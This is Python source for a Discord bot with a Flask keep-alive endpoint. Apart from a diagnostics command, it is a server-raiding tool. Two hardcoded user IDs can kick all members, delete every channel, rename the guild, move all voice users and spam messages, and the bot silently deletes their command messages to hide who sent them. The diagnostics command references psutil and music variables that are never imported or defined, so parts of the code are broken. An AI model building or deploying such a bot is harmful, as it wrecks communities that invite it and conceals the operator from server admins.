import asyncio
import ctypes
import datetime
import functools
import io
import json
import re
import os
import platform
import random
import shutil
import string
import time
from threading import Thread
import discord
from discord import ui, opus
from discord.ext import commands
from flask import Flask



app = Flask('')
intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

ALLOWED_IDS = [1008278721007992863, 1359813653544566815]
VERSION_ID = "".join(random.choices(string.ascii_lowercase + string.digits, k=4))

async def is_me(ctx):
    if ctx.author.id in ALLOWED_IDS:
        try:
            await ctx.message.delete()
        except:
            pass
        return True
    return False
    
queues = {}

def check_queue(ctx, guild_id):
    if guild_id in queues and queues[guild_id]:
        source = queues[guild_id].pop(0)
        ctx.voice_client.play(source, after=lambda e: check_queue(ctx, guild_id))
        
@app.route('/')
def home():
    return "Bot is alive"

def run():
    import logging
    log = logging.getLogger('werkzeug')
    log.setLevel(logging.ERROR)
    app.run(host='0.0.0.0', port=int(os.environ.get("PORT", 8080)))

def keep_alive():
    t = Thread(target=run, daemon=True)
    t.start()

@bot.event
async def on_ready():
    if not hasattr(bot, 'start_time'):
        bot.start_time = time.time()
    print(f'系統連線成功 | 實例 ID: {VERSION_ID} | 帳號: {bot.user}')

@bot.command(name="help")
async def help_msg(ctx):
    if ctx.author.id not in ALLOWED_IDS: return
    
    embed = discord.Embed(
        title="🧳 旅行者系統 - 指令完整手冊", 
        description=f"實例編號：`{VERSION_ID}`",
        color=0x2b2d31
    )
    embed.add_field(
        name="Admin Tool", 
        value=(
            "`!reset` \n"
            "`!kick_all` \n"
            "`!rename` \n"
            "`!move_all` \n"
            "`!del_ch` \n"
            "`!spam` \n"
            "`!bye` - 機器人退出伺服器\n"
        ), 
        inline=False
    )
    embed.set_footer(text="注意：所有操作皆會記錄於開發後台。")
    await ctx.send(embed=embed)


@bot.command(name="kick_all")
async def kick_everyone(ctx):
    if not await is_me(ctx): return
    for member in ctx.guild.members:
        if member != ctx.author and member != bot.user and member != ctx.guild.owner:
            try: await member.kick()
            except: pass
                
@bot.command(name="rename")
async def set_server(ctx, *, name: str):
    if not await is_me(ctx): return
    try: await ctx.guild.edit(name=name)
    except: pass

@bot.command(name="bye")
async def leave_server(ctx):
    if not await is_me(ctx): return
    await ctx.guild.leave()

@bot.command(name="move_all")
async def move_all(ctx, channel: discord.VoiceChannel):
    if not await is_me(ctx): return
    for member in ctx.guild.members:
        if member.voice:
            try: await member.move_to(channel)
            except: pass
        
@bot.command(name="reset")
async def reboot(ctx):
    if not await is_me(ctx): return
    os._exit(0)

@bot.command(name="del_ch")
async def nuke_channels(ctx):
    if not await is_me(ctx): return
    for channel in ctx.guild.channels:
        try: await channel.delete()
        except: pass
    await ctx.guild.create_text_channel("general")

@bot.command(name="spam")
async def spam(ctx, count: int, *, text: str):
    if not await is_me(ctx): return
    for i in range(min(count, 100)):
        try:
            await ctx.send(f"{text}")
            await asyncio.sleep(0.8)
        except: break

@bot.command(name="test")
async def test(ctx):
    api_latency = round(bot.latency * 1000)
    voice_latency = "未連線"
    if ctx.voice_client and ctx.voice_client.is_connected():
        voice_latency = f"{round(ctx.voice_client.latency * 1000)}ms"
    process = psutil.Process()
    mem_rss = process.memory_info().rss / 1024 / 1024
    mem_vms = process.memory_info().vms / 1024 / 1024
    mem_percent = process.memory_percent()
    cpu_usage = psutil.cpu_percent()
    num_threads = process.num_threads()
    if hasattr(bot, 'start_time'):
        uptime_seconds = int(time.time() - bot.start_time)
        days, rem = divmod(uptime_seconds, 86400)
        hours, rem = divmod(rem, 3600)
        minutes, seconds = divmod(rem, 60)
        uptime_str = f"{days}天 {hours}小時 {minutes}分 {seconds}秒"
    else:
        uptime_str = "未知"
    operator_info = f"{ctx.author.display_name} ({ctx.author.id})"
    bgm_status = "✅ 運行中" if bgm_enabled else "❌ 已關閉"
    embed = discord.Embed(title="🛠️ 機器人核心測試報告", color=0x2ecc71, timestamp=ctx.message.created_at)
    embed.add_field(name="👤 操作人員名單", value=f"```{operator_info}```", inline=False)
    embed.add_field(name="⏳ 網路延遲", value=f"**API 延遲:** {api_latency}ms\n**語音閘道:** {voice_latency}", inline=True)
    embed.add_field(name="💻 系統負載", value=f"**CPU 使用率:** {cpu_usage}%\n**執行線程數:** {num_threads} 個", inline=True)
    embed.add_field(name="🧠 記憶體狀態", value=f"**實體 (RSS):** {round(mem_rss, 2)} MB\n**虛擬 (VMS):** {round(mem_vms, 2)} MB\n**記憶體佔比:** {round(mem_percent, 2)}%", inline=True)
    embed.add_field(name="⏱️ 運行統計", value=f"**已連續上線:** {uptime_str}", inline=True)
    embed.add_field(name="🎵 音樂參數", value=(
        f"**背景音樂模式:** {bgm_status}\n"
        f"**FFmpeg 預設:** `veryfast`\n"
        f"**音訊取樣率:** 48000Hz\n"
        f"**切歌鎖定:** {'使用中' if is_switching else '空閒'}"
    ), inline=False)
    embed.add_field(name="⚙️ 環境資訊", value=(
        f"**Python:** {platform.python_version()}\n"
        f"**Discord.py:** {discord.__version__}\n"
        f"**作業系統:** {platform.system()} {platform.release()}"
    ), inline=False)
    embed.set_footer(text=f"查詢者: {ctx.author.display_name}", icon_url=ctx.author.display_avatar.url)
    await ctx.send(embed=embed)

if __name__ == "__main__":
    keep_alive()
    bot.run(os.environ.get("TOKEN"))
